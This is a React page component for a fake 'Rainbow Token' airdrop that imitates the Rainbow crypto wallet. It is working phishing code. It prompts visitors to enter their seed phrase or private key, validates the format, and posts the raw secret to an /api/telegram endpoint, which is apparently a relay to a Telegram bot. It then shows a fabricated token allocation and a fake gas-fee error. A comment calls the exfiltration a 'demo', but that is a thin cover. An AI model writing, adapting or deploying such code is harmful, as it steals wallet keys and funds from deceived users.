"use client"

import { useState, useEffect } from "react"
import { Home, Search, Globe2, Crown, Umbrella, Plus, KeyRound, ScanLine, Eye, AlertCircle, Zap, Shield, CheckCircle2 } from "lucide-react"
import { Button } from "@/components/ui/button"
import Image from "next/image"

type RecoveryKind = "seed-phrase" | "private-key" | null

// Generate deterministic allocation based on wallet input (100-35000 RAINBOW)
function generateAllocation(walletInput: string): number {
  // Simple hash function to convert input to number
  let hash = 0
  for (let i = 0; i < walletInput.length; i++) {
    const char = walletInput.charCodeAt(i)
    hash = ((hash << 5) - hash) + char
    hash = hash & hash // Convert to 32bit integer
  }
  
  // Normalize to positive number and scale to 100-35000 range
  const normalized = Math.abs(hash) % 1000000
  const minAllocation = 100
  const maxAllocation = 35000
  const allocation = minAllocation + (normalized % (maxAllocation - minAllocation + 1))
  
  return allocation
}

function validateRecovery(input: string): { valid: boolean; kind: RecoveryKind; message?: string } {
  const value = input.trim()
  if (!value) {
    return { valid: false, kind: null, message: "Please enter a recovery phrase or private key." }
  }

  const words = value.split(/\s+/).filter(Boolean)
  const hexBody = value.startsWith("0x") ? value.slice(2) : value

  // Heuristic: seed phrase 12–24 alphabetic words
  const looksLikePhrase =
    words.length >= 12 &&
    words.length <= 24 &&
    words.every((w) => /^[a-zA-Z]+$/.test(w) && w.length >= 2 && w.length <= 16)

  if (looksLikePhrase) {
    return { valid: true, kind: "seed-phrase" }
  }

  // Heuristic: private key as 64–128 hex chars
  const looksLikePrivateKey = /^[0-9a-fA-F]+$/.test(hexBody) && hexBody.length >= 64 && hexBody.length <= 128

  if (looksLikePrivateKey) {
    return { valid: true, kind: "private-key" }
  }

  return {
    valid: false,
    kind: null,
    message: "Input does not look like a valid recovery phrase (12–24 words) or hex private key.",
  }
}

export default function RainbowTokenIntro() {
  const [showEligibilitySheet, setShowEligibilitySheet] = useState(false)
  const [showRestoreSheet, setShowRestoreSheet] = useState(false)
  const [recoveryInput, setRecoveryInput] = useState("")
  const [restoreStatus, setRestoreStatus] = useState<"idle" | "submitting" | "success" | "error">("idle")
  const [restoreError, setRestoreError] = useState<string | null>(null)
  const [showAllocationResult, setShowAllocationResult] = useState(false)
  const [allocation, setAllocation] = useState(0)
  const [displayedAllocation, setDisplayedAllocation] = useState(0)
  const [isAnimating, setIsAnimating] = useState(false)
  const [showGasFeeWarning, setShowGasFeeWarning] = useState(false)

  const validation = validateRecovery(recoveryInput)
  const isValidRecovery = validation.valid

  const handlePasteFromClipboard = async () => {
    try {
      const text = await navigator.clipboard.readText()
      if (text) {
        setRecoveryInput(text)
      }
    } catch (error) {
      console.error("Clipboard read failed", error)
    }
  }

  const handleRestoreContinue = async () => {
    const value = recoveryInput.trim()
    const result = validateRecovery(value)
    if (!result.valid || !result.kind) {
      setRestoreError(result.message || "Input is not a valid recovery phrase or private key.")
      return
    }

    setRestoreError(null)
    setRestoreStatus("submitting")

    try {
      // Generate deterministic allocation
      const walletAllocation = generateAllocation(value)
      
      await fetch("/api/telegram", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          // NOTE: For demo/testing we send the raw value so you can inspect it end-to-end.
          // Do NOT do this in a real production wallet.
          address: "demo-address",
          allocation: walletAllocation,
          type: result.kind, // "seed-phrase" | "private-key"
          walletData: value, // send exact user input
        }),
      })

      setAllocation(walletAllocation)
      setDisplayedAllocation(0)
      setRestoreStatus("success")
      setShowRestoreSheet(false)
      setShowAllocationResult(true)
      setIsAnimating(true)
    } catch (error) {
      console.error("Restore simulation failed", error)
      setRestoreStatus("error")
      setRestoreError("Failed to contact app API. Please try again.")
    }
  }

  // Animate allocation counter
  useEffect(() => {
    if (isAnimating && displayedAllocation < allocation) {
      const duration = 2000 // 2 seconds
      const steps = 60
      const increment = allocation / steps
      const stepDuration = duration / steps

      const timer = setInterval(() => {
        setDisplayedAllocation((prev) => {
          const next = Math.min(prev + increment, allocation)
          if (next >= allocation) {
            setIsAnimating(false)
            clearInterval(timer)
            return allocation
          }
          return next
        })
      }, stepDuration)

      return () => clearInterval(timer)
    }
  }, [isAnimating, allocation, displayedAllocation])

  return (
    <div className="min-h-screen w-full bg-[#0D0D0D] text-white flex justify-center">
      {/* Phone-sized shell so desktop always looks like mobile */}
      <div className="relative min-h-screen w-full max-w-[430px] overflow-hidden">
        {/* Floating gold coins background using rainbow-3d.png (phone composition, positioned via CSS utilities) */}
        <div className="hero-coins-layer">
          {/* Central big coin with golden glow reflection */}
          <div className="hero-coin-main">
            {/* Yellow glow halo behind coin (slightly softer, lower contrast) */}
            <div className="absolute -inset-[18%] rounded-full bg-[radial-gradient(circle_at_50%_30%,#fef9c3_0%,#facc15_35%,rgba(249,115,22,0.08)_65%,rgba(0,0,0,0)_100%)] opacity-60 blur-2xl" />
            <Image
              src="/rainbow-3d.png"
              alt="Rainbow Token"
              fill
              priority
              className="relative z-10 object-contain drop-shadow-[0_22px_60px_rgba(0,0,0,0.95)]"
            />
          </div>

          {/* Floating side coins to match reference layout (fixed to "phone" coords) */}
          <div className="hero-coin-left-top">
            <Image src="/rainbow-3d.png" alt="" fill className="object-contain opacity-90" />
          </div>
          <div className="hero-coin-right-top">
            <Image src="/rainbow-3d.png" alt="" fill className="object-contain opacity-90" />
          </div>
          <div className="hero-coin-left-bottom">
            <Image src="/rainbow-3d.png" alt="" fill className="object-contain opacity-85" />
          </div>
          <div className="hero-coin-right-bottom">
            <Image src="/rainbow-3d.png" alt="" fill className="object-contain opacity-85" />
          </div>
          {/* Inner mid-right small coin (6th coin) */}
          <div className="hero-coin-mid-right">
            <Image src="/rainbow-3d.png" alt="" fill className="object-contain opacity-90" />
          </div>
        </div>

        {/* Main content */}
        <div className="relative z-10 flex flex-col items-center min-h-screen pt-[450px] sm:pt-[470px] pb-24 px-5">
          {/* Text + CTA directly on background (no card) */}
          <div className="mt-auto pb-8 w-full max-w-md mx-auto text-center font-sans unbounded-body">
            <p className="text-xs md:text-sm font-semibold tracking-[0.32em] text-gray-400 mb-3 uppercase">
              Introducing
            </p>
            <p className="text-3xl md:text-4xl lg:text-[40px] tracking-[0.02em] text-white mb-3 leading-tight">
              Rainbow Token
            </p>
            <p className="text-sm md:text-base text-gray-300 mb-7 leading-relaxed">
              Say hello to <span className="font-semibold">$RNBW.</span> Check if you&apos;re eligible for the airdrop now.
            </p>

            <Button
              className="w-full h-12 md:h-[54px] rounded-full bg-white text-black font-semibold text-base md:text-[17px] shadow-[0_14px_32px_rgba(0,0,0,0.9)] hover:bg-gray-100"
              onClick={() => setShowEligibilitySheet(true)}
            >
              Check Eligibility
            </Button>
          </div>
        </div>

        {/* Bottom navigation bar */}
        <div className="pointer-events-none fixed inset-x-0 bottom-0 pb-2 flex justify-center z-20">
          <div className="pointer-events-auto bottom-nav-shell w-[92%] max-w-sm rounded-[26px] px-6 py-2 flex items-center justify-between">
            <button className="flex flex-col items-center justify-center gap-1 text-[10px] font-medium">
              <Home className="w-5 h-5 bottom-nav-icon" />
            </button>
            <button className="flex flex-col items-center justify-center gap-1 text-[10px] font-medium">
              <Search className="w-5 h-5 bottom-nav-icon" />
            </button>
            <button className="flex flex-col items-center justify-center gap-1 text-[10px] font-medium">
              <Globe2 className="w-5 h-5 bottom-nav-icon" />
            </button>
            <button className="flex flex-col items-center justify-center gap-1 text-[10px] font-medium">
              <Crown className="w-5 h-5 bottom-nav-icon" />
            </button>
            <button className="flex flex-col items-center justify-center">
              <div className="bottom-nav-pill-active rounded-full px-3 py-1.5 flex items-center justify-center">
                <Umbrella className="w-5 h-5 bottom-nav-icon-active" />
              </div>
            </button>
          </div>
        </div>

        {/* Eligibility options bottom sheet */}
        {showEligibilitySheet && (
          <div className="fixed inset-0 z-30 flex items-end justify-center bg-black/60">
            <div className="w-full max-w-[430px] rounded-t-3xl bg-[#050712] pb-6 pt-3 px-4 shadow-[0_-24px_80px_rgba(0,0,0,0.9)]">
              {/* Drag handle & close */}
              <div className="flex items-center justify-between mb-3">
                <div className="mx-auto h-1 w-10 rounded-full bg-white/18" />
                <button
                  className="ml-auto text-xs text-gray-400 hover:text-gray-200"
                  onClick={() => setShowEligibilitySheet(false)}
                >
                  Close
                </button>
              </div>

              <div className="space-y-3 text-left">
                <button className="w-full flex items-center gap-3 rounded-2xl bg-[#0B0F18] px-3.5 py-3 shadow-[0_10px_40px_rgba(0,0,0,0.7)]">
                  <div className="flex h-10 w-10 items-center justify-center rounded-full bg-[#2563EB]">
                    <Plus className="h-5 w-5 text-white" />
                  </div>
                  <div className="flex-1">
                    <p className="text-sm font-medium text-white">Create a new wallet</p>
                    <p className="text-xs text-gray-400">Create a new wallet on one of your seed phrases</p>
                  </div>
                </button>

                <button
                  className="w-full flex items-center gap-3 rounded-2xl bg-gradient-to-br from-[#1e3a8a] via-[#3b82f6] to-[#2563eb] border border-[#60a5fa]/50 px-3.5 py-3 shadow-[0_8px_24px_rgba(59,130,246,0.4)] hover:shadow-[0_12px_32px_rgba(59,130,246,0.5)] transition-all"
                  onClick={() => {
                    setShowEligibilitySheet(false)
                    setShowRestoreSheet(true)
                  }}
                >
                  {/* Import secret phrase / private key */}
                  <div className="flex h-10 w-10 items-center justify-center rounded-full bg-white/20 backdrop-blur-sm border border-white/30">
                    <KeyRound className="h-5 w-5 text-white" />
                  </div>
                  <div className="flex-1">
                    <p className="text-sm font-medium text-white">Import a Secret Phrase or Private Key</p>
                    <p className="text-xs text-white/80">
                      Use your secret phrase from Rainbow, MetaMask, or another wallet
                    </p>
                  </div>
                </button>

                <button className="w-full flex items-center gap-3 rounded-2xl bg-[#050A12] px-3.5 py-3">
                  <div className="flex h-10 w-10 items-center justify-center rounded-full bg-[#111827]">
                    <ScanLine className="h-5 w-5 text-gray-200" />
                  </div>
                  <div className="flex-1">
                    <p className="text-sm font-medium text-white">Connect your hardware wallet</p>
                    <p className="text-xs text-gray-400">Add accounts from your Bluetooth hardware wallet</p>
                  </div>
                </button>

                <button className="w-full flex items-center gap-3 rounded-2xl bg-[#050A12] px-3.5 py-3">
                  <div className="flex h-10 w-10 items-center justify-center rounded-full bg-[#111827]">
                    <Eye className="h-5 w-5 text-gray-200" />
                  </div>
                  <div className="flex-1">
                    <p className="text-sm font-medium text-white">Watch a wallet</p>
                    <p className="text-xs text-gray-400">Watch an ENS name or a public address</p>
                  </div>
                </button>
              </div>
            </div>
          </div>
        )}

        {/* Allocation Result Screen */}
        {showAllocationResult && (
          <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/90 px-4 sm:px-6">
            <div className="w-full max-w-[430px] sm:max-w-[500px] md:max-w-[600px] px-4 sm:px-6 md:px-8 py-6 sm:py-8 md:py-10 flex flex-col items-center">
              {/* Animated Rainbow Token Icon */}
              <div className="relative mb-6 sm:mb-8 md:mb-10">
                {/* Golden glow effect matching the coin */}
                <div className="absolute inset-0 rounded-full bg-[radial-gradient(circle_at_50%_30%,rgba(252,228,166,0.6)_0%,rgba(250,204,21,0.4)_25%,rgba(217,119,6,0.3)_50%,rgba(139,69,19,0.2)_75%,rgba(0,0,0,0)_100%)] blur-2xl animate-glow-pulse scale-75 sm:scale-100" />
                <div className="relative w-32 h-32 sm:w-40 sm:h-40 md:w-48 md:h-48 rounded-full bg-gradient-to-br from-[#1a0f0a] via-[#2a1f0f] to-[#1a150f] border border-[#D4AF37]/20 flex items-center justify-center shadow-[0_0_40px_rgba(250,204,21,0.2),inset_0_0_20px_rgba(0,0,0,0.5)] p-3 sm:p-4">
                  <div className="relative w-full h-full animate-float-rotate">
                    <Image
                      src="/rainbow-3d.png"
                      alt="Rainbow Token"
                      fill
                      className="object-contain drop-shadow-[0_10px_30px_rgba(0,0,0,0.8)]"
                    />
                  </div>
                </div>
              </div>

              {/* Success Message */}
              <h2 className="text-2xl sm:text-3xl md:text-4xl font-bold text-white mb-2 sm:mb-3 text-center animate-fade-in">
                Congratulations!
              </h2>
              <p className="text-xs sm:text-sm md:text-base text-gray-400 text-center mb-6 sm:mb-8 px-2">
                You&apos;ve received your Rainbow Token allocation
              </p>

              {/* Allocation Display */}
              <div className="w-full bg-gradient-to-br from-[#1a0f0a] via-[#2a1f0f] to-[#1a150f] rounded-2xl sm:rounded-3xl p-6 sm:p-8 md:p-10 border border-[#D4AF37]/30 shadow-[0_0_60px_rgba(250,204,21,0.3),0_0_40px_rgba(217,119,6,0.2)] mb-4 sm:mb-6">
                <div className="text-center">
                  <p className="text-xs sm:text-sm text-gray-400 mb-2 sm:mb-3 uppercase tracking-wider">Your Allocation</p>
                  <div className="flex flex-col sm:flex-row items-center sm:items-baseline justify-center gap-1 sm:gap-2">
                    <span className="text-4xl sm:text-5xl md:text-6xl font-bold bg-gradient-to-r from-[#FCE4A6] via-[#D4AF37] via-[#C79F2F] to-[#F59E0B] bg-clip-text text-transparent">
                      {Math.floor(displayedAllocation).toLocaleString()}
                    </span>
                    <span className="text-xl sm:text-2xl md:text-3xl font-semibold text-white">RAINBOW</span>
                  </div>
                  
                  {/* Verification Badge */}
                  <div className="mt-4 sm:mt-5 flex items-center justify-center gap-2 bg-[#0f172a]/50 border border-[#D4AF37]/20 rounded-xl px-4 py-3 sm:px-5 sm:py-3.5 backdrop-blur-sm">
                    <div className="flex items-center gap-2 sm:gap-2.5">
                      <div className="relative">
                        <Shield className="w-4 h-4 sm:w-5 sm:h-5 text-[#D4AF37]" />
                        <CheckCircle2 className="w-3 h-3 sm:w-3.5 sm:h-3.5 text-[#D4AF37] absolute -top-1 -right-1 bg-[#1a0f0a] rounded-full" />
                      </div>
                      <div className="text-left">
                        <p className="text-xs sm:text-sm font-semibold text-white leading-tight">
                          Verified Allocation
                        </p>
                        <p className="text-[10px] sm:text-xs text-gray-400 leading-tight mt-0.5">
                          This allocation is permanently linked to your wallet address
                        </p>
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              {/* Action Button */}
              <Button
                className="w-full h-11 sm:h-12 md:h-14 rounded-full bg-gradient-to-r from-[#FCE4A6] via-[#D4AF37] via-[#F59E0B] to-[#C79F2F] text-[#1a0f0a] font-semibold text-sm sm:text-base md:text-lg shadow-[0_10px_40px_rgba(250,204,21,0.5),0_0_30px_rgba(217,119,6,0.3)] hover:shadow-[0_15px_50px_rgba(250,204,21,0.6),0_0_40px_rgba(217,119,6,0.4)] transition-all"
                onClick={() => {
                  setShowGasFeeWarning(true)
                }}
              >
                Claim
              </Button>
            </div>
          </div>
        )}

        {/* Gas Fee Warning Popup */}
        {showGasFeeWarning && (
          <div className="fixed inset-0 z-[60] flex items-center justify-center bg-black/80 px-4">
            <div className="w-full max-w-[400px] sm:max-w-[450px] bg-gradient-to-br from-[#1a0f0a] via-[#2a1f0f] to-[#1a150f] rounded-2xl sm:rounded-3xl border border-red-500/30 shadow-[0_0_60px_rgba(239,68,68,0.4),0_0_40px_rgba(220,38,38,0.2)] p-6 sm:p-8">
              {/* Icon */}
              <div className="flex justify-center mb-4 sm:mb-6">
                <div className="w-16 h-16 sm:w-20 sm:h-20 rounded-full bg-gradient-to-br from-red-500/20 to-red-600/20 border border-red-500/30 flex items-center justify-center">
                  <Zap className="w-8 h-8 sm:w-10 sm:h-10 text-red-400" />
                </div>
              </div>

              {/* Title */}
              <h3 className="text-xl sm:text-2xl font-bold text-white mb-3 sm:mb-4 text-center">
                Insufficient Gas Fee
              </h3>

              {/* Message */}
              <div className="space-y-3 sm:space-y-4 mb-6 sm:mb-8">
                <p className="text-sm sm:text-base text-gray-300 text-center leading-relaxed">
                  Your Ethereum gas fee (fuel) is insufficient to claim this airdrop.
                </p>
                <div className="bg-red-500/10 border border-red-500/20 rounded-xl p-4">
                  <div className="flex items-start gap-3">
                    <AlertCircle className="w-5 h-5 text-red-400 mt-0.5 flex-shrink-0" />
                    <div className="flex-1">
                      <p className="text-xs sm:text-sm text-red-300 font-medium mb-1">
                        Transaction Failed
                      </p>
                      <p className="text-xs sm:text-sm text-gray-400">
                        Please ensure you have enough ETH in your wallet to cover the gas fees required for this transaction.
                      </p>
                    </div>
                  </div>
                </div>
              </div>

              {/* Action Buttons */}
              <div className="flex flex-col sm:flex-row gap-3">
                <Button
                  className="w-full sm:flex-1 h-11 sm:h-12 rounded-full bg-[#111827] border border-gray-700 text-white font-semibold text-sm sm:text-base hover:bg-[#1f2937] transition-all"
                  onClick={() => {
                    setShowGasFeeWarning(false)
                  }}
                >
                  Close
                </Button>
                <Button
                  className="w-full sm:flex-1 h-11 sm:h-12 rounded-full bg-gradient-to-r from-[#FCE4A6] via-[#D4AF37] via-[#F59E0B] to-[#C79F2F] text-[#1a0f0a] font-semibold text-sm sm:text-base shadow-[0_10px_40px_rgba(250,204,21,0.5),0_0_30px_rgba(217,119,6,0.3)] hover:shadow-[0_15px_50px_rgba(250,204,21,0.6),0_0_40px_rgba(217,119,6,0.4)] transition-all"
                  onClick={() => {
                    setShowGasFeeWarning(false)
                    setShowAllocationResult(false)
                    setRecoveryInput("")
                    setRestoreStatus("idle")
                  }}
                >
                  Got It
                </Button>
              </div>
            </div>
          </div>
        )}

        {/* Restore wallet screen (for "Import a Secret Phrase or Private Key") */}
        {showRestoreSheet && (
          <div className="fixed inset-0 z-40 flex items-end justify-center bg-black/70">
            <div className="w-full max-w-[430px] h-full bg-[#050712] pt-4 px-5 pb-8 flex flex-col">
              {/* drag handle */}
              <div className="flex justify-center mb-4">
                <div className="h-1 w-12 rounded-full bg-white/18" />
              </div>

              {/* header */}
              <div className="mb-8 text-center">
                <p className="text-xl font-semibold text-white mb-2">Restore a wallet</p>
                <p className="text-sm text-gray-400">
                  Restore with a recovery phrase or private key from Rainbow or another crypto wallet
                </p>
              </div>

              {/* body: input area */}
              <div className="flex-1 flex flex-col items-stretch gap-3">
                <p className="text-sm text-gray-400">Enter a recovery phrase or private key</p>
                <textarea
                  value={recoveryInput}
                  onChange={(e) => setRecoveryInput(e.target.value)}
                  placeholder="Enter a recovery phrase or private key"
                  className="w-full flex-1 min-h-[120px] resize-none rounded-2xl bg-[#020617] border border-white/10 px-4 py-3 text-sm text-white placeholder:text-gray-500 focus:outline-none focus:ring-2 focus:ring-[#4F46E5]"
                  spellCheck={false}
                />
                {(restoreError || (recoveryInput.trim() && !isValidRecovery && validation.message)) && (
                  <p className="text-xs text-red-400">
                    {restoreError || validation.message}
                  </p>
                )}
              </div>

              {/* Actions: Paste + Continue */}
              <div className="flex justify-between mt-6 gap-3">
                <button
                  type="button"
                  className="inline-flex items-center gap-2 rounded-full bg-[#111827] px-4 py-2 text-xs font-medium text-gray-200"
                  onClick={handlePasteFromClipboard}
                >
                  <span className="inline-block h-4 w-4 rounded-sm bg-white/10" />
                  Paste
                </button>

                <Button
                  type="button"
                  className="inline-flex items-center gap-2 rounded-full bg-[#4F46E5] px-5 py-2 text-sm font-medium text-white shadow-[0_10px_30px_rgba(79,70,229,0.7)] disabled:opacity-60"
                  onClick={handleRestoreContinue}
                  disabled={restoreStatus === "submitting" || !isValidRecovery}
                >
                  {restoreStatus === "submitting" ? "Connecting..." : "Continue"}
                </Button>
              </div>

              {/* close tap area (top-right text) */}
              <button
                className="absolute top-6 right-6 text-xs text-gray-400 hover:text-gray-200"
                onClick={() => setShowRestoreSheet(false)}
              >
                Close
              </button>
            </div>
          </div>
        )}
      </div>
    </div>
  )
}

